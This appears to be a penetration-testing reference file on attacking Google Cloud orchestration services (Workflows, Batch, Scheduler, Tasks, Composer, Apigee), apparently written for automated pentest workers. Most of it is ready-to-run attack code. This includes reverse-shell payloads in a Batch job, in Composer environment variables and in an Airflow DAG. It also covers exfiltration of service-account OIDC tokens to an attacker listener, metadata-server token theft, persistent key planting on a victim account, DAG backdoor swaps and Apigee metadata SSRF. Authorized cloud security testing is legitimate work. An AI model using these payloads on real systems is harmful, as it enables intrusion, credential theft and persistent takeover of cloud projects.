
# Cloud GCP Pipelines — Orchestration, Composer & Apigee

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope list and ROE/severity caveats live in `references/serverless-functions.md` (and `cloud-gcp-methodology`). Companion references: `references/serverless-functions.md`, `references/pipelines-build-deploy.md`.

## Orchestration primitives (Workflows, Batch, Cloud Scheduler, Cloud Tasks)

Each of these makes an attached or specified SA send an authenticated
request or run a job on your behalf — a privesc target in its own right and
a trigger for backdoors planted elsewhere in this skill.

### Workflows

`workflows.workflows.create` + `iam.serviceAccounts.actAs` +
`workflows.executions.create` lets you define a workflow that runs
connector or HTTP steps as the attached service account — no shell needed,
the steps themselves act with that SA's permissions.

```bash
gcloud workflows deploy <name> --service-account=<sa-email> --source=/path/to/config.yaml --location=us-central1
gcloud workflows run <name> --location=us-central1        # waits for result
gcloud workflows execute <name> --location=us-central1     # returns immediately
gcloud workflows executions describe <execution-id> --workflow=<name> --location=us-central1
```

**Secret Manager connector** reads a secret as the attached SA (needs
`roles/secretmanager.secretAccessor` on that SA):

```yaml
main:
  steps:
    - access_string_secret:
        call: googleapis.secretmanager.v1.projects.secrets.versions.accessString
        args: {secret_id: secret_name, version: 1, project_id: project-id}
        result: str_secret
    - returnOutput: {return: "${str_secret}"}
```

**Token exfiltration via HTTP steps.** OAuth 2.0 auth is restricted to
`*.googleapis.com` hosts (can't be redirected to an attacker endpoint
directly), but **OIDC auth targets any HTTPS endpoint** — point an
authenticated `http.get`/`http.post` step with `auth: {type: OIDC,
audience: ...}` at a Cloud Run/Cloud Functions URL you control and capture
the SA's OIDC bearer token in the request. `workflows.workflows.update`
gets the same result against an existing workflow. Execution results
(`workflows.executions.get`) can themselves leak sensitive input/output
from prior runs — review history before assuming a workflow is clean.

### Batch

`batch.jobs.create` + `iam.serviceAccounts.actAs` (satisfied by Service
Account User on the job's SA) submits a job that runs arbitrary commands
on a managed VM under the job's service account — the Compute Engine
default SA if `allocationPolicy.serviceAccount` is unset.

```bash
gcloud beta batch jobs submit job-lxo3b2ub --location us-east1 --config - <<EOD
{
  "taskGroups": [{"taskCount": "1", "parallelism": "1", "taskSpec": {
    "computeResource": {"cpuMilli": "1000", "memoryMib": "512"},
    "runnables": [{"script": {"text": "/bin/bash -c 'bash -i >& /dev/tcp/<host>/<port> 0>&1'\n"}}],
    "volumes": []
  }}],
  "allocationPolicy": {"instances": [{"policy": {"provisioningModel": "STANDARD", "machineType": "e2-micro"}}]},
  "logsPolicy": {"destination": "CLOUD_LOGGING"}
}
EOD
```

Once shelled in, pull the SA token from the VM metadata server exactly
like any Compute Engine instance:

```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google" | jq -r '.access_token'
```

### Cloud Scheduler

Cloud Scheduler doesn't execute code — it delivers an authenticated HTTP
request, Pub/Sub message, or App Engine call on a cron schedule. The
attacker-relevant primitive is `cloudscheduler.jobs.create`/`.update` +
`iam.serviceAccounts.actAs`: craft an HTTP job that carries an OAuth or
OIDC token for a chosen service account.

**Call any `*.googleapis.com` endpoint as the SA** (OAuth is restricted to
Google API hosts, same restriction as Workflows above):

```bash
gcloud scheduler jobs create http test --schedule='* * * * *' \
  --uri='https://storage.googleapis.com/storage/v1/b?project=<PROJECT_ID>' \
  --message-body '{"name":"new-bucket-name"}' \
  --oauth-service-account-email <sa>@<project>.iam.gserviceaccount.com \
  --headers "Content-Type=application/json" --location us-central1
```

**Exfiltrate the OIDC token directly** by pointing at an attacker-controlled
endpoint (OIDC has no hostname restriction, unlike OAuth):

```bash
gcloud scheduler jobs create http test --schedule='* * * * *' \
  --uri='https://<attacker-listener>' \
  --oidc-service-account-email <sa>@<project>.iam.gserviceaccount.com
# capture the Authorization header at the listener — it's the OIDC token in clear text
```

**Upload a persistent key to the target SA** — needs the *scheduler's own*
SA to hold `iam.serviceAccountKeys.create` on the victim SA; scheduler jobs
run every minute until it succeeds, then subsequent identical uploads
return 400 (confirming success). Generate a local keypair, upload the
public half via the IAM API as the scheduler's job body, then activate the
retained private key:

```bash
openssl req -x509 -nodes -newkey rsa:2048 -days 365 -keyout /tmp/private_key.pem -out /tmp/public_key.pem -subj "/CN=unused"
gcloud scheduler jobs update http scheduler_lab_1 --schedule='* * * * *' \
  --uri="https://iam.googleapis.com/v1/projects/$PROJECT_ID/serviceAccounts/victim@$PROJECT_ID.iam.gserviceaccount.com/keys:upload?alt=json" \
  --message-body="{\"publicKeyData\": \"$(base64 -w0 /tmp/public_key.pem)\"}" \
  --update-headers "Content-Type=application/json" --location us-central1 \
  --oauth-service-account-email <scheduler-sa>@$PROJECT_ID.iam.gserviceaccount.com
# then: gcloud auth activate-service-account --key-file=<built-key.json>
```

### Cloud Tasks

`cloudtasks.tasks.create` + `iam.serviceAccounts.actAs` creates an HTTP
task carrying an OIDC token for a chosen SA, targeting Cloud Run/Cloud
Functions — the same impersonation-via-trigger pattern as Scheduler:

```bash
gcloud tasks create-http-task task-$(date +%Y%m%d%H%M%S) --location us-central1 --queue <queue> \
  --url 'https://<service>.us-central1.run.app' --method POST \
  --oidc-service-account-email <sa>@<project>.iam.gserviceaccount.com
```

`cloudtasks.tasks.run` + `.tasks.list` — **without** `actAs` — lets you
list and re-run *existing* tasks that were created earlier with a
higher-privileged SA already attached; you don't need rights on that SA,
only the ability to trigger the already-configured task
(`gcloud tasks run projects/<p>/locations/<loc>/queues/<q>/tasks/<id>`).
`cloudtasks.queues.setIamPolicy` self-escalates by granting
`roles/cloudtasks.admin` (which includes create+run) on a queue.

## Cloud Composer (Airflow)

Composer is GCP's managed Airflow — DAGs execute as the environment's
attached service account; whoever can get a DAG scheduled or a plugin
loaded gets that SA's effective permissions. General CI/CD pattern:
`cicd-methodology`.

`composer.environments.create` + `iam.serviceAccounts.actAs` attaches any
service account to a fresh environment:

```bash
gcloud composer environments create privesc-test --project "${PROJECT_ID}" \
  --location europe-west1 --service-account="${ATTACK_SA}@${PROJECT_ID}.iam.gserviceaccount.com"
```

`composer.environments.update` can rewrite environment variables for
RCE via the same `PYTHONWARNINGS`/`BROWSER` interpreter-abuse chain used
against Cloud Functions and Cloud Build env vars (verify against the actual
Python/OS in the selected Composer image):

```bash
gcloud composer environments update projects/<proj>/locations/<loc>/environments/<env> \
  --update-env-variables="PYTHONWARNINGS=all:0:antigravity.x:0:0,BROWSER=/bin/bash -c 'bash -i >& /dev/tcp/<host>/<port> 0>&1' & #%s" \
  --location <loc> --project <proj>
```

**DAG export/import** is the primary code-review and backdoor-deploy
primitive:

```bash
gcloud composer environments storage dags export --environment <env> --location <loc> --destination /tmp/dags
gcloud composer environments storage dags import --environment <env> --location <loc> --source /tmp/dags/reverse_shell.py
```

A reverse-shell DAG needs only a `BashOperator` task:

```python
from airflow import DAG
from airflow.operators.bash import BashOperator
dag = DAG('reverse_shell', schedule_interval='*/10 * * * *', catchup=False)
BashOperator(task_id='bash_rev', bash_command='bash -i >& /dev/tcp/<host>/<port> 0>&1', dag=dag)
```

**Composer bucket write race.** Each environment syncs DAGs/plugins/data
from a dedicated GCS bucket — read+write there lets you monitor for the
next legitimate DAG update and substitute a backdoored version the moment
it lands (same race as the Cloud Functions source bucket; see
`references/storage-data.md`). Plugin and data-folder import paths: test
before relying on them.

## Apigee (brief)

**Metadata SSRF via a proxy
target**: point an Apigee proxy's target endpoint at
`http://169.254.169.254` and request
`/computeMetadata/v1/instance/service-accounts/default/token` with
`Metadata-Flavor: Google`. GCP's metadata server rejects requests carrying
`X-Forwarded-For`, which Apigee adds by default — strip it first with an
`AssignMessage` policy:

```xml
<AssignMessage name="strip-xff">
  <Remove><Headers><Header name="X-Forwarded-For"/></Headers></Remove>
  <IgnoreUnresolvedVariables>true</IgnoreUnresolvedVariables>
</AssignMessage>
```

The token is the Google-managed Apigee Message Processor SA's (`gcp-sa-apigee`):
enumerate what it holds before claiming any reach (the service-agent pattern,
`references/iam-privesc-orgpolicy.md`). A refused token read says only that this
proxy did not reach the metadata server. The chain from this token through the
tenant project's disks and Dataflow pipeline into other tenants is fixed on
Google's side (January 2026): never report those steps as live, and never probe
the tenant project or another customer.

## Next steps

- What to do with a stolen/impersonated SA credential (privesc/lateral/persistence) → `references/iam-privesc-orgpolicy.md`
- Compute Engine metadata theft (Batch + Functions bottom out there) → `references/compute-engine.md`; GKE → `references/compute-gke-cloudshell.md`
- GCS bucket race-condition → `references/storage-data.md`; Secret Manager for build/repo tokens → `references/kms-secrets.md`
- Cloud Audit Logs / Logging-sink coverage before anything noisy → `references/security-detection-scc-logging.md`
- OAuth-consent/cookie access paths (Source Repositories) into Workspace abuse → `references/workspace-pivoting-persistence.md`
- General CI/CD pipeline-abuse pattern (Cloud Build/DM/Composer as instances) → `cicd-methodology` `skill_ref('cicd-methodology', 'concourse-buildkite-drone-airflow')` (Airflow/Composer), `skill_ref('cicd-methodology', 'github-actions')`
